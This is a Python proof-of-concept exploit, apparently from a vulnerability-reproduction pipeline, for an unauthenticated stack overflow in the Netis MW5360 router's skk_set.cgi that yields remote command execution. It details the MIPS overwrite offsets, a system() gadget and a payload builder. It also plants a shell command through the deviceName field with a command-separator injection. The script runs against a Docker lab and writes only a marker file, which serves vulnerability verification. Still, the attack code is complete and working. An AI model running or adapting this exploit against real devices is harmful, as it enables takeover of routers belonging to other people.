#!/usr/bin/env python3
"""VULN-mw5360-75-rce-portfwcheck-ipaddr — Netis Systems MW5360 V1.0.1.7563
unauthenticated skk_set.cgi portFwList=add strcpy-chain stack-buffer overflow
(CWE-121) -> controlled $ra/$fp -> system() command execution (CWE-94).

Strengthens VULN-mw5360-06 (crash-only entry of the same strcpy-chain overflow
of the 0x80-byte buffer at $fp+0x54) to a working control-flow-hijack RCE.
It is a different overflow from VULN-mw5360-73 (the Base64decode write into
the 0x24-byte slot at $fp+0x154): this one is the sequential unchecked
strcpy() chain (ipAddr -> proto -> extPort -> intPort -> decoded comment)
into the 0x80-byte buffer at $fp+0x54.

Path (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi
    -> skk_set 0x419790 -> loop_set 0x4193b4 -> CGI_SET_FUNC_MAP entry 22
       (portFwList, 0x43b458) -> portfw_check 0x418400
       frame 0x180: sw ra,0x17c(sp); sw fp,0x178(sp); move fp,sp
       buffer B = $fp+0x54 (0x80-byte slot; saved $fp at $fp+0x178 =
       B+0x124 and saved $ra at $fp+0x17c = B+0x128)
       strcpy($fp+0x54, ipAddr)                      0x4184d0..0x4184dc
       strcpy($fp+0x54+strlen, proto)                0x4184fc..0x418520
       strcpy($fp+0x54+strlen, extPort)              0x418528..0x418564
       strcpy($fp+0x54+strlen, intPort)              0x41856c..0x4185a8
       Base64decode($fp+0x154, comment)              0x4185c8..0x4185d4
       strcpy($fp+0x54+strlen, $fp+0x154)            0x4185dc..0x418604
       ...
       epilogue 0x418838: move sp,fp; lw ra,0x17c(sp); lw fp,0x178(sp);
       addiu sp,sp,0x180; jr ra (0x418848)

  The four strcpy() calls concatenate attacker strings with no length
  limit.  A concatenation of exactly 0x12b (299) bytes ends with the
  trailing NUL at B+0x12b, which is the top byte of the saved $ra word at
  B+0x128; B+0x124..B+0x127 is saved $fp and B+0x128..B+0x12a are the
  three low bytes of saved $ra.  The payload is split over the four strcpy
  fields with the fifth field (comment) left empty:
    ipAddr  = payload[0:200]    proto   = payload[200:250]
    extPort = payload[250:270]  intPort = payload[270:299]
    comment = ""   (Base64decode puts a NUL at $fp+0x154 = B+0x100; the
               follow-up strcpy(B+strlen(buf)=B+0x12b, $fp+0x154) then
               copies an empty string, so it only writes that NUL at
               B+0x12b -- the top byte of the saved $ra word, completing
               saved $ra = 0x00410238.  The four strcpy fields are the
               sole source of the 299 overflow bytes.  A non-empty
               decoded comment of length past 0x100 would make that
               strcpy's dst exceed its src (B+0x100) and the overlap
               grows the copy unboundedly -> crash, so the comment field
               is deliberately left empty.)
  All payload bytes are percent-encoded uniformly (%XX) so the request
  body length is independent of the payload contents (same guest stack
  layout for calibration and exploit).

  Gadget used (inside netis.cgi .text):
    0x410238 addiu $t8,$fp,0xa0
    0x41023c move  $a0,$t8
    0x410240 jal   0x429ca0    ; system@plt
  Saved $fp = DEST - 0xa0 makes $a0 = DEST.  DEST is a shared-MIB slot
  holding the command: DEST = pMib + 0x1b = the deviceName string (oid
  0x158, pMib+0x1b), written by the same unauthenticated skk_set.cgi
  (`time_set=1&deviceName=<cmd>`).  A shared-MIB slot is used because the
  portfw_check frame's own stack strings sit below the sp that system()
  will reuse (system's stack frame overwrites them before /bin/sh runs).

Checks in this PoC (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. unauthenticated context: skk_get routerState login_flag=0 (no Cookie);
  3. lab: container publishing the port is found; marker absent before;
  4. control: short ipAddr -> HTTP 200 ["SUCCESS"]; marker absent;
  5. setup: unauth POST skk_set.cgi time_set=1&deviceName=<cmd> -> ["SUCCESS"];
  6. calibration: a same-shape 299-byte concatenation (saved $ra = 0x416534
     jr-ra self loop, saved $fp = 0x11111111) spins the skk_set.cgi process;
     reading its /proc/<pid>/mem locates the buffer B, and the
     /proc/<pid>/maps SYSV shared-MIB mapping holds <cmd> at offset 0x1b;
  7. exploit: same-length payload with saved $fp = DEST-0xa0 and
     saved $ra = 0x410238 runs system(cmd) -> marker file == REPRO_NONCE;
  8. after exploit: the exploited CGI is gone; boa still serves /login.html 200.

Usage:
    python3 poc/vuln-mw5360-75-rce-portfwcheck-ipaddr.py --target http://127.0.0.1:56728
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-75-rce-portfwcheck-ipaddr.py --target 127.0.0.1 --port 56728
"""
import argparse
import base64
import http.client
import os
import re
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
PWN_FILE = "/tmp/v75_pwn"

PLEN = 0x12B         # 299 bytes: trailing NUL lands at B+0x12b (saved $ra top byte)
FP_SLOT = 0x124      # B+0x124 = saved $fp ($fp+0x178)
RA_SLOT = 0x128      # B+0x128 = saved $ra ($fp+0x17c); bytes 0x128..0x12a + NUL
GADGET = 0x410238    # addiu $t8,$fp,0xa0; move $a0,$t8; jal system@plt (0x429ca0)
LOOP = 0x416534      # `jr $ra` self-loop at the loop_setTbl epilogue
FILL = b"A" * FP_SLOT
SIG = b"\x11\x11\x11\x11" + b"\x34\x65\x41\x00"
STACK_SPAN = 0x800000  # 8 MiB guest stack mapping under qemu-mipsel-static

# split of the 299-byte concatenation over the four strcpy fields (comment empty)
SPLITS = (("ipAddr", 200), ("proto", 50), ("extPort", 20), ("intPort", 29))


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    """Return (status, body_text); never raises; no proxy; adds X-Repro-Nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: docker container that publishes `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=40)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def dexe_bytes(container, args):
    try:
        r = subprocess.run(["docker", "exec", container] + args, capture_output=True, timeout=40)
        return r.returncode, r.stdout or b""
    except Exception:
        return 1, b""


def find_spinning_cgi(container):
    """PIDs of /qemu-mipsel-static ./skk_set.cgi processes (ours only)."""
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *skk_set.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[0].startswith("/proc/") and \
                parts[1] == "/qemu-mipsel-static" and "skk_set.cgi" in line:
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    """Read the 8 MiB guest stack mapping of `pid`; return (base, bytes)."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    rc, out = dexe_bytes(container,
                         ["/hostbin/busybox", "dd", "if=/proc/%s/mem" % pid,
                          "bs=4096", "skip=%d" % (base // 4096),
                          "count=%d" % (STACK_SPAN // 4096)])
    return base, out


def read_guest_mem(container, pid, addr, size):
    """Read `size` bytes at guest address `addr` from /proc/pid/mem."""
    base = addr & ~0xFFF
    count = (addr - base + size + 0xFFF) // 0x1000 + 1
    rc, out = dexe_bytes(container,
                         ["/hostbin/busybox", "dd", "if=/proc/%s/mem" % pid,
                          "bs=4096", "skip=%d" % (base // 4096),
                          "count=%d" % count])
    return out[addr - base:addr - base + size]


def shm_mappings(container, pid):
    """(start, end, line) for every SysV shared-memory mapping of pid."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    out = []
    for line in maps.splitlines():
        if "SYSV" in line:
            rng = line.split()[0]
            a, b = rng.split("-")
            out.append((int(a, 16), int(b, 16), line))
    return out


def _b64_safe_quote(s, safe="", encoding=None, errors=None):
    """Leave base64 chars (+ / =) literal so the body length is content-independent."""
    return urllib.parse.quote(s, safe="+/=", encoding=encoding or "utf-8",
                              errors=errors or "strict")


def form_body(payload):
    """urlencoded portFwList=add body: payload split over the four strcpy fields,
    comment empty.  Every payload byte is %XX-encoded so the body length is
    independent of the payload contents (same guest stack layout cal == exploit)."""
    if len(payload) != PLEN:
        raise ValueError("payload must be %d bytes" % PLEN)
    parts = ["mode_name=skk_set", "app=virtual", "wl_link=0",
             "portFwList=add", "portFwList_set=add"]
    off = 0
    for name, n in SPLITS:
        val = payload[off:off + n]
        off += n
        parts.append(name + "=" + "".join("%%%02X" % b for b in val))
    parts.append("comment=")
    return ("&".join(parts)).encode("ascii")


def post_form(url, params, timeout=15):
    data = urllib.parse.urlencode(params, quote_via=urllib.parse.quote).encode()
    return http_request(url, method="POST", data=data,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        timeout=timeout)


def build_cal_payload():
    """Calibration: saved $fp = 0x11111111, saved $ra = jr $ra (self loop)."""
    b = bytearray(FILL + b"XXXX" + b"\x34\x65\x41")
    b[FP_SLOT:FP_SLOT + 4] = (0x11111111).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = LOOP.to_bytes(4, "little")[:3]
    return bytes(b)


def build_exploit_payload(dest):
    """Exploit: saved $fp = dest-0xa0 (gadget a0 = dest), saved $ra = GADGET."""
    b = bytearray(FILL + b"XXXX" + b"\x34\x65\x41")
    b[FP_SLOT:FP_SLOT + 4] = (dest - 0xA0).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = GADGET.to_bytes(4, "little")[:3]
    return bytes(b)


def send_raw(host, port, body, nonce_val):
    """Fire the skk_set POST over http.client (blocking; call in a thread)."""
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=60)
            c.request("POST", SKKSET, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                SKKSET, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        # 1 — baseline
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        st, body = http_request(base + STATE_QUERY)
        m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
        lf = m.group(1) if m else "?"
        checks.add("unauthenticated context: skk_get routerState login_flag=0 "
                   "(no Cookie sent)", st == 200 and lf == "0",
                   "HTTP %s login_flag=%s" % (st, lf))

        # 2 — lab container + clean marker
        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel to read the guest stack" % port)
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 3 — control: benign short fields behave normally
        d_ctl = {"mode_name": "skk_set", "app": "virtual", "wl_link": "0",
                 "portFwList": "add", "portFwList_set": "add", "ipAddr": "1.2.3.4",
                 "proto": "1", "extPort": "80", "intPort": "80", "comment": "b2s="}
        ctl_data = urllib.parse.urlencode(d_ctl, quote_via=_b64_safe_quote).encode()
        st, body = http_request(
            base + SKKSET, method="POST", data=ctl_data,
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('control: POST skk_set.cgi portFwList=add short fields '
                   '-> 200 ["SUCCESS"]', st == 200 and '"SUCCESS"' in body,
                   "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("control: benign fields leave the marker file absent",
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 4 — command lives in shared MIB: deviceName (pMib+0x1b, oid 0x158)
        cmd = ":;echo %s>%s;kill -9 $PPID #" % (nonce_val, PWN_FILE)
        if len(cmd) > 64:
            finish("FAIL", "command length %d exceeds deviceName 64-char limit" % len(cmd))
        st, body = post_form(base + SKKSET,
                             {"mode_name": "skk_set", "time_set": "1", "deviceName": cmd})
        checks.add("setup: unauth skk_set.cgi time_set=1&deviceName=<cmd> -> [\"SUCCESS\"]",
                   st == 200 and '"SUCCESS"' in body, "HTTP %s body=%r" % (st, body[:80]))

        # 5 — calibration request (same body length as exploit)
        cal_body = form_body(build_cal_payload())
        exp_body_dummy = form_body(build_exploit_payload(0x2B48001B))
        if len(cal_body) != len(exp_body_dummy):
            finish("FAIL", "calibration body length != exploit body length")
        print("[info] body length=%d (calibration == exploit)" % len(cal_body))
        dexe(cont, "rm -f /tmp/lock_all.lock; true")
        send_raw(host, port, cal_body, nonce_val)

        B = None
        hung_pid = None
        dest = None
        deadline = time.time() + 15.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idxs = []
                k = 0
                while True:
                    k = dump.find(SIG, k)
                    if k < 0:
                        break
                    idxs.append(k)
                    k += 1
                if not idxs:
                    continue
                i = max(idxs)          # overflow buffer copy (comment copy is lower)
                cand = i - FP_SLOT
                # portfw_check()'s entry loop memsets the 0x80-byte compare buffer at
                # $fp+0xd4 = B+0x80 and writes the comparison string there, so only
                # B+0x101..B+0x123 of the 'A' fill survives.  The bytes between that
                # loop's write and the signature are still our fill: 0x23 (35) 'A's.
                # The word in the saved-$fp slot must be 0x11111111 and the saved-$ra
                # slot the 3 low bytes of the LOOP address.
                if cand < 0 or dump[i - 0x23:i] != b"A" * 0x23 or \
                        dump[i:i + 4] != (0x11111111).to_bytes(4, "little") or \
                        dump[i + 4:i + 7] != LOOP.to_bytes(4, "little")[:3]:
                    continue
                B = sbase + cand
                hung_pid = pid
                break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning skk_set.cgi stack contains the signature; "
                   "B measured", B is not None,
                   ("B=0x%x pid=%s" % (B, hung_pid)) if B is not None else
                   "no signature in stack")

        # 6 — calibration of the shared-MIB slot that holds <cmd>
        if B is not None and hung_pid is not None:
            for a, b, line in shm_mappings(cont, hung_pid):
                if b - a <= 0x1000:
                    continue
                shm = read_guest_mem(cont, hung_pid, a, b - a)
                off = shm.find(cmd.encode())
                if off >= 0 and off == 0x1B:
                    dest = a + off
                    break
            checks.add("calibration: shared-MIB mapping holds deviceName <cmd> at offset 0x1b",
                       dest is not None,
                       ("pMib=0x%x DEST=0x%x" % (dest - 0x1B, dest)) if dest is not None else
                       "cmd not found at offset 0x1b of any SysV mapping")
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning skk_set.cgi stack with the signature")
        if dest is None:
            finish("FAIL", "calibration failed: deviceName command not found at pMib+0x1b")

        # lab-only cleanup: the killed calibration CGI leaves /tmp/lock_all.lock
        dexe(cont, "rm -f /tmp/lock_all.lock; true")

        # 7 — exploit request
        exp_body = form_body(build_exploit_payload(dest))
        print("[info] exploit body length=%d dest=0x%x saved_fp=0x%x" % (
            len(exp_body), dest, dest - 0xA0))
        send_raw(host, port, exp_body, nonce_val)

        got = ""
        deadline = time.time() + 25.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        # 8 — CGI ended (killed via $PPID); boa still serving
        left = find_spinning_cgi(cont)
        t0 = time.time()
        while left and time.time() - t0 < 8.0:
            time.sleep(0.2)
            left = find_spinning_cgi(cont)
        checks.add("exploit: exploited skk_set.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST skk_set.cgi portFwList=add ipAddr/proto/extPort/"
               "intPort strcpy chain (299B, comment empty) overflowed portfw_check()'s "
               "0x80-byte stack buffer at $fp+0x54; saved $fp/$ra overwritten "
               "($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; jal "
               "system@0x429ca0), saved $fp=0x%x -> a0=0x%x = pMib+0x1b holding "
               "the deviceName string set by unauth skk_set time_set=1; %s == "
               "REPRO_NONCE (B=0x%x, NUL at B+0x12b completes saved $ra)" % (
                   dest - 0xA0, dest, PWN_FILE, B))
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
